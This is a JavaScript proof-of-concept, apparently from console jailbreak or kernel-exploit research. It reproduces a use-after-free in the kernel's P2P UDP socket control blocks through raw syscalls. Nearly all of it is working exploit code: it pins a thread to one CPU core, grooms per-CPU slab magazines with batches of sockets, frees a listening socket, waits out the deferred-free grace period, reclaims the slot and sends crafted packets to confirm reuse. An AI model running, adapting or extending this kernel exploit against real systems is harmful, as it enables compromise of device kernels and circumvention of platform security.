// S1 UAF repro — CORRECTED (the mag/uaf probes don't fire on current console: recv2 silent).
// Two fixes vs net_s1_mag.js, both grounded: (1) CPU-PIN the ROP thread (cpuset_setaffinity core0) BEFORE
// the sequence — finding-s1-cap62-attack.md STAGE A: "pinning is REQUIRED; without it free+reclaim land on
// different per-CPU magazines". (2) WAIT the EPOCH grace period after the frees — inpcb free is
// epoch-deferred (net_s1_uaf.js waits 150ms); net_s1_mag reclaimed immediately, before the deferred
// uma_zfree returned the slot. Keep net_s1_mag's magazine shaping (drain ND, free L1+NF to watermark,
// reclaim NR). udpp2p inpcb zone = 0x1d8 (kernel-verified); reclaim with the same socket type (P2P=10).
//   recv1=26 => listener alive (baseline). recv2>0 => freed listener slot reused by a live inpcb => UAF fired.
// Beacons: S1F.

const P = 0x5000, S = 0x1234, Q = 0x6001, P2PUDP = 3658;
const NF = 7, ND = 14, NR = 20;
const EPOCH_NS = 150000000;       // 150 ms epoch grace wait after the frees
const SYS_SOCKET = 0x61, SYS_BIND = 0x68, SYS_LISTEN = 0x6a, SYS_CLOSE = 0x6;
const SYS_SENDTO = 0x85, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_GETPID = 0x14;
const SYS_SETAFFINITY = 0x1e8;
const DGRAM = 2, MSG_DONTWAIT = 0x80, P2P = 10;

function sc(id, a = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: a }; }
function sin(port) {
  const s = malloc(16);
  write8(s, 16); write8(s + 1, AF_INET); write8(s + 2, (port >> 8) & 0xff); write8(s + 3, port & 0xff);
  write8(s + 4, 0x7f); write8(s + 7, 1); return s;
}
function injbuf() {
  const b = [0xff, 0x87, (S >> 8) & 0xff, S & 0xff, (P >> 8) & 0xff, P & 0xff,
    0x11, 0x11, 0x11, 0x11, 0, 0, 0, 0, 0x50, 0x02, 0xff, 0xff, 0, 0, 0, 0];
  const p = malloc(b.length); for (let i = 0; i < b.length; i++) write8(p + i, b[i]); return { p, len: b.length };
}

let st = null;

function poc_run() {
  const bk = native_context.stage.backing;
  const sinP = sin(P), sinQ = sin(Q), sinU = sin(P2PUDP), inj = injbuf();
  const cpumask = malloc(16); for (let i = 0; i < 16; i++) write8(cpumask + i, 0); write8(cpumask, 0x01); // core0 only
  const calls = []; let slot = 1; const push = (c) => { calls.push(c); return slot++; };
  const ts = (ns) => { const t = malloc(16); write64(t, 0); write64(t + 8, ns); return t; };

  // (FIX 1) pin this thread to core0 BEFORE anything: cpuset_setaffinity(LEVEL_WHICH=3, WHICH_TID=1, id=-1, size=16, mask)
  const sl_pin = push(sc(SYS_SETAFFINITY, [3, 1, 0xffffffffffffffffn, 16, cpumask]));

  const u = sc(SYS_SOCKET, [AF_INET, DGRAM, 0]); u.socket = true; push(u);
  const ubind = sc(SYS_BIND, [0, sinQ, 16]);
  const l1 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l1);
  const l1bind = sc(SYS_BIND, [0, sinP, 16]); const l1lis = sc(SYS_LISTEN, [0, 1]);
  const l1close = sc(SYS_CLOSE, [0]);
  l1.forward = [{ to: l1bind, arg: 0 }, { to: l1lis, arg: 0 }, { to: l1close, arg: 0 }];
  const rb1 = malloc(64), rb2 = malloc(64);
  const inj1 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const inj2 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const rcv1 = sc(SYS_RECVFROM, [0, rb1, 64, MSG_DONTWAIT, 0, 0]);
  const rcv2 = sc(SYS_RECVFROM, [0, rb2, 64, MSG_DONTWAIT, 0, 0]);
  u.forward = [{ to: ubind, arg: 0 }, { to: inj1, arg: 0 }, { to: rcv1, arg: 0 }, { to: inj2, arg: 0 }, { to: rcv2, arg: 0 }];

  push(ubind); push(l1bind); push(l1lis);
  const sl_i1 = push(inj1); push(sc(SYS_NANOSLEEP, [ts(20000000), 0])); const sl_r1 = push(rcv1);

  for (let i = 0; i < ND; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));   // drain allocbucket (kept open)
  const fillers = [];
  for (let i = 0; i < NF; i++) { const f = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(f); fillers.push(f); }
  const sl_cl = push(l1close);
  for (const f of fillers) { const c = sc(SYS_CLOSE, [0]); f.forward = [{ to: c, arg: 0 }]; push(c); }

  // (FIX 2) wait the epoch grace period so the deferred uma_zfree actually returns the slots to the zone
  push(sc(SYS_NANOSLEEP, [ts(EPOCH_NS), 0]));

  for (let i = 0; i < NR; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));   // reclaim: serve magazine, pop L1 slot

  const l2 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l2);
  const l2bind = sc(SYS_BIND, [0, sinP, 16]); const l2lis = sc(SYS_LISTEN, [0, 1]);
  l2.forward = [{ to: l2bind, arg: 0 }, { to: l2lis, arg: 0 }];
  const sl_l2b = push(l2bind); push(l2lis);
  const sl_i2 = push(inj2); push(sc(SYS_NANOSLEEP, [ts(20000000), 0])); const sl_r2 = push(rcv2);
  const sl_live = push(sc(SYS_GETPID, []));

  st = { sl_pin, sl_i1, sl_r1, sl_cl, sl_l2b, sl_i2, sl_r2, sl_live, rb1: rb1 - bk, rb2: rb2 - bk };
  return calls;
}

function R(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }
function H(off, n) { let s = ''; for (let i = 0; i < n; i++) s += stage_view.getUint8(off + i).toString(16).padStart(2, '0'); return s; }

function poc_main() {
  if (!st) { beacon('S1F', 'state missing'); flush_beacons(); return; }
  const r1 = R(st.sl_r1), r2 = R(st.sl_r2);
  beacon('S1F', `pin=${R(st.sl_pin)} inject1=${R(st.sl_i1)} recv1=${r1} ${r1 > 0 ? H(st.rb1, Math.min(r1, 16)) : ''} close=${R(st.sl_cl)} l2bind=${R(st.sl_l2b)}`);
  flush_beacons();
  beacon('S1F', `inject2=${R(st.sl_i2)} recv2=${r2} ${r2 > 0 ? H(st.rb2, Math.min(r2, 16)) : ''} LIVE=${R(st.sl_live)}`);
  flush_beacons();
  beacon('S1F', `VERDICT path=${r1 > 0 ? 'OK' : 'NO-BASELINE'} UAF=${r2 > 0 ? 'FIRED(reused freed inpcb after close)' : 'silent'} [pin+epoch-wait]`);
  flush_beacons();
}
